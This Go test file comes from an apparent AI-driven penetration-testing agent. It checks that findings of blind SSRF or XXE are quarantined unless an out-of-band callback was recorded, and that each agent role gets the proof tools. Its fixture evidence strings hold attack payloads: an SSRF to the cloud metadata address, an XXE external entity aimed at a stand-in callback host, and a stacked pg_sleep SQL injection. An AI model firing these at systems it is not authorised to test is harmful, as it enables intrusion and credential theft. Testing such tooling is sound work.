package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"

	actool "obsidra-sdk/tool"

	"obsidra/db"
)

// fakeOOBCollaborator is an in-memory collaborator: real token shape, real hit matching,
// no network and no expiry bookkeeping (expiry is covered in db/oob_test.go).
type fakeOOBCollaborator struct {
	hits []db.OOBHit
	next int64
}

func (f *fakeOOBCollaborator) NewOOBToken(_ context.Context, taskID int64, purpose string, _ time.Duration) (*db.OOBToken, error) {
	f.next++
	return &db.OOBToken{Token: fmt.Sprintf("%032x", f.next), TaskID: taskID, Purpose: purpose}, nil
}

func (f *fakeOOBCollaborator) ListOOBHits(_ context.Context, taskID int64, token string, afterID int64, limit int) ([]db.OOBHit, error) {
	out := []db.OOBHit{}
	for _, h := range f.hits {
		if h.TaskID != taskID || h.ID <= afterID || (token != "" && h.Token != token) {
			continue
		}
		out = append(out, h)
	}
	return out, nil
}

func (f *fakeOOBCollaborator) OOBPublicURL() string { return "https://oob.example" }

// findingGateFixture is one task with a worker ToolSet wired to a fake collaborator.
type findingGateFixture struct {
	db  *db.DB
	ts  *ToolSet
	oob *fakeOOBCollaborator
}

func newFindingGateFixture(t *testing.T, withCollaborator bool) *findingGateFixture {
	t.Helper()
	d := testDB(t)
	// Registered as a cleanup, not deferred: deferred Close runs before the database
	// cleanups registered here, which would then hit a closed pool.
	t.Cleanup(func() { _ = d.Close() })
	task, err := d.CreateTaskWithOptions("oob gate", "prove a blind class", db.TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create task: %v", err)
	}
	t.Cleanup(func() { _ = d.DeleteTask(task.ID) })
	ts := NewToolSet(d.Exploration(task.ExplorationID), "worker")
	ts.SetTaskID(task.ID)
	f := &findingGateFixture{db: d, ts: ts, oob: &fakeOOBCollaborator{}}
	if withCollaborator {
		ts.SetOOB(f.oob)
	}
	return f
}

// reportFindingFiles calls report_finding and returns the parsed JSON payload plus whether
// the first line marked it quarantined.
func (f *findingGateFixture) reportFindingFiles(t *testing.T, payload map[string]any) (map[string]any, bool) {
	t.Helper()
	full := map[string]any{}
	for k, v := range payload {
		full[k] = v
	}
	for k, v := range map[string]string{
		"conditions": "fixture target state and accounts", "controls": "fixture baseline and negative control",
		"observed": "fixture raw observation", "inference": "fixture security inference", "unknowns": "fixture remaining unknowns",
	} {
		if _, ok := full[k]; !ok {
			full[k] = v
		}
	}
	raw, _ := json.Marshal(full)
	res, err := f.ts.addFinding().Call(context.Background(), raw, nil)
	if err != nil {
		t.Fatalf("report_finding: %v", err)
	}
	text := res.Flatten()
	first, rest, _ := strings.Cut(text, "\n")
	quarantined := strings.Contains(first, "QUARANTINED")
	var out map[string]any
	if err := json.Unmarshal([]byte(rest), &out); err != nil {
		t.Fatalf("decode result: %v; raw=%s", err, text)
	}
	return out, quarantined
}

// findingStatus reads the recorded row back: the gate is only real if it changed the write,
// not just the message.
func (f *findingGateFixture) findingStatus(t *testing.T, result map[string]any) (string, string) {
	t.Helper()
	idRaw, _ := result["finding_id"].(string)
	var id int64
	if _, err := fmt.Sscan(idRaw, &id); err != nil || id <= 0 {
		t.Fatalf("result carries no finding_id: %v", result["finding_id"])
	}
	row, err := f.db.GetFinding(id)
	if err != nil {
		t.Fatalf("GetFinding(%d): %v", id, err)
	}
	return row.Status, row.AcceptanceReason
}

type findingGateCase struct {
	vulnClass, name, summary, evidence string
}

var (
	blindSSRF = findingGateCase{
		vulnClass: "SSRF", name: "Blind SSRF in the image importer",
		summary:  "The upload endpoint fetched a url we supplied and never returned the body",
		evidence: `POST /api/import {"url":"https://oob.example/oob/` + strings.Repeat("a", 32) + `"} -> 202, no response body`,
	}
	blindXXE = findingGateCase{
		vulnClass: "XXE", name: "Blind XXE in the SOAP endpoint",
		summary:  "An external DTD was fetched out of band and no error came back",
		evidence: `POST /soap <!ENTITY % x SYSTEM "http://oob.example/oob/`, // token appended by test
	}
)

// The gate exists because "the target called back" is the entire claim of a blind class:
// without a recorded hit there is nothing to stand behind, so the finding is quarantined
// rather than reported on suspicion.
func TestBlindClassWithoutCallbackIsQuarantined(t *testing.T) {
	f := newFindingGateFixture(t, true)
	result, quarantined := f.reportFindingFiles(t, map[string]any{
		"vulnclass": blindSSRF.vulnClass, "name": blindSSRF.name, "severity": "high",
		"summary": blindSSRF.summary, "evidence": blindSSRF.evidence,
	})
	if !quarantined {
		t.Fatalf("a blind SSRF with no recorded callback was accepted: %v", result)
	}
	note, _ := result["acceptance_note"].(string)
	for _, want := range []string{"oob_create", "oob_hits", "record_fact"} {
		if !strings.Contains(note, want) {
			t.Errorf("the quarantine note must tell the model to use %q, got %q", want, note)
		}
	}
	status, reason := f.findingStatus(t, result)
	if status != db.FindingQuarantined {
		t.Fatalf("stored status = %q, want %q", status, db.FindingQuarantined)
	}
	if !strings.Contains(reason, "callback") {
		t.Errorf("stored acceptance reason = %q, want it to name the missing callback", reason)
	}
}

// A recorded callback on the token the finding quotes is the proof: the same class is
// accepted, and the tool result hands back the hit so the model can cite it.
func TestBlindClassWithRecordedCallbackIsAccepted(t *testing.T) {
	f := newFindingGateFixture(t, true)
	tok, err := f.oob.NewOOBToken(t.Context(), f.ts.taskID, "xxe", 0)
	if err != nil {
		t.Fatalf("mint: %v", err)
	}
	f.oob.hits = append(f.oob.hits, db.OOBHit{
		ID: 1, Token: tok.Token, TaskID: f.ts.taskID, Proto: "dns",
		RemoteAddr: "203.0.113.9", ReceivedAt: time.Now(),
	})
	evidence := blindXXE.evidence + tok.Token + "\" %d;> -> entity resolved, external fetch observed"
	result, quarantined := f.reportFindingFiles(t, map[string]any{
		"vulnclass": blindXXE.vulnClass, "name": blindXXE.name, "severity": "high",
		"summary": blindXXE.summary, "evidence": evidence,
	})
	if quarantined {
		t.Fatalf("a blind XXE whose cited token has a recorded callback was quarantined: %v", result)
	}
	status, reason := f.findingStatus(t, result)
	if status != db.FindingPending || reason != "" {
		t.Fatalf("stored finding must be pending with no reason, got %q %q", status, reason)
	}
	warnings, _ := result["acceptance_warnings"].([]any)
	var joined []string
	for _, w := range warnings {
		if s, ok := w.(string); ok {
			joined = append(joined, s)
		}
	}
	if !strings.Contains(strings.Join(joined, " "), "callback") {
		t.Errorf("the accepted finding must carry the hit as evidence, warnings=%v", warnings)
	}
}

// Citing a token with no callback must not be vouched for by a stale hit on another token
// of the same task: that would let any earlier probe prove any later blind claim.
func TestBlindClassWithAnUnprovenCitedTokenIsQuarantined(t *testing.T) {
	f := newFindingGateFixture(t, true)
	stale, err := f.oob.NewOOBToken(t.Context(), f.ts.taskID, "earlier probe", 0)
	if err != nil {
		t.Fatalf("mint: %v", err)
	}
	f.oob.hits = append(f.oob.hits, db.OOBHit{ID: 1, Token: stale.Token, TaskID: f.ts.taskID, Proto: "http"})
	fresh, err := f.oob.NewOOBToken(t.Context(), f.ts.taskID, "this probe", 0)
	if err != nil {
		t.Fatalf("mint: %v", err)
	}
	evidence := blindXXE.evidence + fresh.Token + "\" %d;>"
	result, quarantined := f.reportFindingFiles(t, map[string]any{
		"vulnclass": blindXXE.vulnClass, "name": blindXXE.name, "severity": "high",
		"summary": blindXXE.summary, "evidence": evidence,
	})
	if !quarantined {
		t.Fatalf("a blind finding citing a token with zero hits was accepted because another token had one: %v", result)
	}
}

// In-band proof is untouched: an SSRF with an internal response body, and a time-based
// blind SQLi, are findings regardless of whether any callback ever arrived.
func TestInBandFindingsAreNotProofGated(t *testing.T) {
	f := newFindingGateFixture(t, true)
	cases := []findingGateCase{
		{"SSRF", "Metadata reachable through image import", "the server fetched 169.254.169.254 and returned its body", "GET /api/import?url=http://169.254.169.254/latest/meta-data/ -> 200 with iam/ in the body"},
		{"SQL injection", "Blind SQLi in product id", "pg_sleep made the request take 8 seconds", "GET /product?id=1;SELECT pg_sleep(8) -> 8032ms vs 41ms baseline"},
	}
	for _, c := range cases {
		result, quarantined := f.reportFindingFiles(t, map[string]any{
			"vulnclass": c.vulnClass, "name": c.name, "severity": "high",
			"summary": c.summary, "evidence": c.evidence,
		})
		if quarantined {
			t.Errorf("%s was gated although it carries in-band proof: %v", c.name, result)
		}
	}
}

// Without a collaborator a blind class cannot be proven at all; the finding is quarantined
// with a reason that says why, instead of vanishing or claiming proof it cannot have.
func TestBlindClassWithoutCollaboratorIsQuarantined(t *testing.T) {
	f := newFindingGateFixture(t, false)
	result, quarantined := f.reportFindingFiles(t, map[string]any{
		"vulnclass": blindSSRF.vulnClass, "name": blindSSRF.name, "severity": "high",
		"summary": blindSSRF.summary, "evidence": blindSSRF.evidence,
	})
	if !quarantined {
		t.Fatalf("a blind finding was accepted with no collaborator wired: %v", result)
	}
	note, _ := result["acceptance_note"].(string)
	if !strings.Contains(note, "no callback service") {
		t.Errorf("the note must say the deployment has no callback service, got %q", note)
	}
}

// Every role that can file a finding must be able to prove one: the planner and the
// human-facing agent file findings too, so they get the same proof tools when the
// collaborator is wired (and none when it is not, because a tool that can only fail is
// worse than no tool).
func TestEveryFindingRoleGetsTheProofTools(t *testing.T) {
	f := newFindingGateFixture(t, true)
	has := func(tools []actool.CoreTool, name string) bool {
		for _, tool := range tools {
			if tool.Name() == name {
				return true
			}
		}
		return false
	}
	for role, tools := range map[string][]actool.CoreTool{
		"worker":  f.ts.WorkerTools(),
		"planner": f.ts.PlannerTools(),
		"main":    f.ts.MainAgentTools(),
	} {
		for _, name := range []string{"oob_create", "oob_hits"} {
			if !has(tools, name) {
				t.Errorf("%s tool set is missing %s although the collaborator is wired", role, name)
			}
		}
		if !has(tools, "report_finding") {
			t.Errorf("%s tool set is missing report_finding", role)
		}
	}
	f.ts.SetOOB(nil)
	for role, tools := range map[string][]actool.CoreTool{
		"planner": f.ts.PlannerTools(),
		"main":    f.ts.MainAgentTools(),
	} {
		if has(tools, "oob_create") || has(tools, "oob_hits") {
			t.Errorf("%s still offers the proof tools with no collaborator wired", role)
		}
	}
}
